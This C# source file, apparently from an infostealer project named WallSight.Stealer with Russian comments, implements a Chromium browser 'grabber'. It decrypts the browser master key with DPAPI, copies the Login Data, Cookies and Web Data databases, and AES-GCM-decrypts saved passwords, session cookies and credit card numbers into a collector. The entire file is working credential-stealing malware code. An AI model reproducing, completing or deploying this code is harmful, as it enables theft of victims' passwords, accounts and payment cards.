using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.Data.Sqlite;
using Microsoft.Win32;

namespace WallSight.Stealer.Core
{
    public abstract class ChromiumGrabberBase
    {
        protected abstract IEnumerable<(string Name, string Path)> Browsers { get; }

        public void Extract()
        {
            var v20Browsers = new List<(string Name, string ProfilePath)>();

            foreach (var (name, profilePath) in Browsers)
            {
                try
                {
                    string localStatePath = Path.Combine(profilePath, "Local State");
                    if (!File.Exists(localStatePath))
                        continue;

                    string? encryptedKeyB64 = ReadEncryptedKey(localStatePath);
                    if (string.IsNullOrEmpty(encryptedKeyB64))
                    {
                        Collector.BrowserErrors.Add(
                            $"{name} browser have no encrypted key in local state."
                        );
                        continue;
                    }

                    byte[] encryptedKey = Convert.FromBase64String(encryptedKeyB64);
                    string prefix = Encoding.ASCII.GetString(
                        encryptedKey,
                        0,
                        Math.Min(5, encryptedKey.Length)
                    );

                    if (prefix.StartsWith("DPAPI"))
                    {
                        byte[] masterKey = DecryptMasterKeyV10(encryptedKey);
                        if (masterKey != null)
                            ProcessBrowserData(name, profilePath, masterKey);
                    }
                    else if (prefix.StartsWith("APPB"))
                    {
                        v20Browsers.Add((name, profilePath));
                    }
                }
                catch (Exception ex)
                {
                    Collector.BrowserErrors.Add($"[{name}] {ex.Message}");
                }
            }

            foreach (var (name, profilePath) in v20Browsers)
            {
                try
                {
                    string? exePath = FindBrowserExePath(name);
                    if (string.IsNullOrEmpty(exePath))
                    {
                        Collector.BrowserErrors.Add($"[{name}] EXE not found");
                        continue;
                    }
                    byte[] masterKey = GetMasterKeyV20(exePath, profilePath);
                    if (masterKey != null)
                        ProcessBrowserData(name, profilePath, masterKey);
                }
                catch (Exception ex)
                {
                    Collector.BrowserErrors.Add($"[{name}] v20: {ex.Message}");
                }
            }
        }

        protected virtual string? ReadEncryptedKey(string localStatePath)
        {
            try
            {
                string json = File.ReadAllText(localStatePath);
                using JsonDocument doc = JsonDocument.Parse(json);
                JsonElement root = doc.RootElement;
                if (!root.TryGetProperty("os_crypt", out JsonElement osCrypt))
                    return null;
                if (osCrypt.TryGetProperty("app_bound_encrypted_key", out JsonElement appBound))
                    return appBound.GetString();
                if (osCrypt.TryGetProperty("encrypted_key", out JsonElement encKey))
                    return encKey.GetString();
                return null;
            }
            catch
            {
                return null;
            }
        }

        protected virtual byte[] DecryptMasterKeyV10(byte[] encryptedKey)
        {
            byte[] keyBlob = new byte[encryptedKey.Length - 5];
            Array.Copy(encryptedKey, 5, keyBlob, 0, keyBlob.Length);
            return ProtectedData.Unprotect(keyBlob, null, DataProtectionScope.CurrentUser);
        }

        protected virtual byte[] GetMasterKeyV20(string exePath, string profilePath) => null!; // заглушка

        protected virtual void ProcessBrowserData(string name, string profilePath, byte[] masterKey)
        {
            var dbFiles = new List<string>();
            try
            {
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Login Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Cookies", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Web Data", SearchOption.AllDirectories)
                );
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add($"[{name}] Scan error: {ex.Message}");
                return;
            }

            foreach (var filePath in dbFiles.Distinct())
            {
                string dbType = Path.GetFileName(filePath);
                try
                {
                    ProcessSingleFile(name, filePath, dbType, masterKey);
                }
                catch (Exception ex)
                {
                    Collector.BrowserErrors.Add($"[{name}] {dbType}: {ex.Message}");
                }
            }
        }

        // Обработка одного файла – виртуальный, чтобы Yandex мог перехватить "Ya Passman Data"
        protected virtual void ProcessSingleFile(
            string name,
            string filePath,
            string dbType,
            byte[] masterKey
        )
        {
            // Для всех браузеров, кроме Yandex, обрабатываем стандартные файлы
            ProcessDatabaseFile(name, filePath, dbType, masterKey);
        }

        // ---------- Стандартная обработка SQLite БД ----------

        protected virtual void ProcessDatabaseFile(
            string name,
            string dbPath,
            string dbType,
            byte[] masterKey
        )
        {
            string tempDb = Path.Combine(
                Path.GetTempPath(),
                $"{Guid.NewGuid():N}_{dbType.Replace(" ", "_")}"
            );
            try
            {
                using var src = File.Open(
                    dbPath,
                    FileMode.Open,
                    FileAccess.Read,
                    FileShare.ReadWrite | FileShare.Delete
                );
                using var dst = File.Create(tempDb);
                src.CopyTo(dst);
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add($"[{name}] Cannot copy {dbType}: {ex.Message}");
                return;
            }

            try
            {
                using var conn = new SqliteConnection($"Data Source={tempDb};Mode=ReadOnly");
                conn.Open();

                if (dbType == "Login Data")
                {
                    using var cmd = conn.CreateCommand();
                    cmd.CommandText =
                        "SELECT action_url, username_value, password_value FROM logins";
                    using var reader = cmd.ExecuteReader();
                    while (reader.Read())
                    {
                        try
                        {
                            string url = reader.GetString(0);
                            string username = reader.GetString(1);
                            byte[] encrypted = (byte[])reader.GetValue(2);
                            string? password = DecryptValue(encrypted, masterKey);
                            if (password != null)
                                Collector.BrowserPasswords.Add(
                                    new BrowserPassword(url, username, password)
                                );
                        }
                        catch { }
                    }
                }
                else if (dbType == "Cookies")
                {
                    using var cmd = conn.CreateCommand();
                    cmd.CommandText =
                        "SELECT host_key, name, encrypted_value, path, expires_utc FROM cookies";
                    using var reader = cmd.ExecuteReader();
                    while (reader.Read())
                    {
                        try
                        {
                            string domain = reader.GetString(0);
                            string cookieName = reader.GetString(1);
                            byte[] encrypted = (byte[])reader.GetValue(2);
                            string? value = DecryptValue(encrypted, masterKey);
                            if (value != null)
                            {
                                Collector.BrowserCookies.Add(
                                    new BrowserCookie(
                                        domain,
                                        cookieName,
                                        value,
                                        reader.GetString(3),
                                        DateTime.FromFileTimeUtc(reader.GetInt64(4))
                                    )
                                );
                            }
                        }
                        catch { }
                    }
                }
                else if (dbType == "Web Data")
                {
                    using var cmd = conn.CreateCommand();
                    cmd.CommandText =
                        "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards";
                    using var reader = cmd.ExecuteReader();
                    while (reader.Read())
                    {
                        try
                        {
                            string nameOnCard = reader.GetString(0);
                            string expMonth = reader.GetString(1);
                            string expYear = reader.GetString(2);
                            byte[] encrypted = (byte[])reader.GetValue(3);
                            string? cardNumber = DecryptValue(encrypted, masterKey);
                            if (cardNumber != null)
                                Collector.BrowserCreditCards.Add(
                                    new BrowserCreditCard(nameOnCard, cardNumber, expMonth, expYear)
                                );
                        }
                        catch { }
                    }
                }
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add($"[{name}] {dbType} read error: {ex.Message}");
            }
            finally
            {
                try
                {
                    File.Delete(tempDb);
                }
                catch { }
            }
        }

        // ---------- Универсальный расшифровщик (AES-GCM) ----------

        protected virtual string? DecryptValue(byte[] encrypted, byte[] key)
        {
            if (encrypted == null || encrypted.Length < 28)
                return null;

            try
            {
                int offset = 0;
                if (
                    encrypted.Length >= 3
                    && encrypted[0] == 0x76
                    && encrypted[1] == 0x31
                    && (encrypted[2] == 0x30 || encrypted[2] == 0x31)
                )
                    offset = 3;

                if (encrypted.Length < offset + 12 + 16)
                    return null;

                byte[] nonce = new byte[12];
                Array.Copy(encrypted, offset, nonce, 0, 12);
                byte[] tag = new byte[16];
                Array.Copy(encrypted, encrypted.Length - 16, tag, 0, 16);
                int cipherLen = encrypted.Length - offset - 12 - 16;
                if (cipherLen <= 0)
                    return null;
                byte[] ciphertext = new byte[cipherLen];
                Array.Copy(encrypted, offset + 12, ciphertext, 0, cipherLen);

                byte[] plain = new byte[cipherLen];
                using var aes = new AesGcm(key, 16);
                aes.Decrypt(nonce, ciphertext, tag, plain);
                return Encoding.UTF8.GetString(plain);
            }
            catch
            {
                return null;
            }
        }

        protected virtual string? DecryptValueWithAAD(byte[] encrypted, byte[] key, byte[] aad)
        {
            if (encrypted == null || encrypted.Length < 28)
                return null;

            foreach (int offset in new[] { 0, 3 })
            {
                try
                {
                    if (offset == 3)
                    {
                        if (
                            encrypted.Length < 3
                            || encrypted[0] != 0x76
                            || encrypted[1] != 0x31
                            || (encrypted[2] != 0x30 && encrypted[2] != 0x31)
                        )
                            continue;
                    }

                    if (encrypted.Length < offset + 12 + 16)
                        continue;

                    byte[] nonce = new byte[12];
                    Array.Copy(encrypted, offset, nonce, 0, 12);
                    byte[] tag = new byte[16];
                    Array.Copy(encrypted, encrypted.Length - 16, tag, 0, 16);
                    int cipherLen = encrypted.Length - offset - 12 - 16;
                    if (cipherLen <= 0)
                        continue;
                    byte[] ciphertext = new byte[cipherLen];
                    Array.Copy(encrypted, offset + 12, ciphertext, 0, cipherLen);

                    byte[] plain = new byte[cipherLen];
                    using var aes = new AesGcm(key, 16);
                    aes.Decrypt(nonce, ciphertext, tag, plain, aad);
                    return Encoding.UTF8.GetString(plain);
                }
                catch { }
            }
            return null;
        }

        // ---------- Поиск пути к исполняемому файлу браузера ----------

        protected virtual string? FindBrowserExePath(string browserName)
        {
            var exeMap = new Dictionary<string, string>
            {
                { "Chrome", "chrome.exe" },
                { "Edge", "msedge.exe" },
                { "Brave", "brave.exe" },
                { "Opera", "opera.exe" },
                { "OperaGX", "opera.exe" },
                { "Vivaldi", "vivaldi.exe" },
                { "Chromium", "chrome.exe" },
                { "ComodoDragon", "dragon.exe" },
                { "CocCoc", "coccoc.exe" },
                { "360Browser", "360browser.exe" },
            };
            if (!exeMap.TryGetValue(browserName, out string? exeName))
                return null;

            try
            {
                string keyPath = $@"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{exeName}";
                using var key = Registry.LocalMachine.OpenSubKey(keyPath);
                if (key != null)
                {
                    string? fullPath = key.GetValue("")?.ToString();
                    if (!string.IsNullOrEmpty(fullPath) && File.Exists(fullPath))
                        return fullPath;
                }
                return null;
            }
            catch
            {
                return null;
            }
        }
    }
}
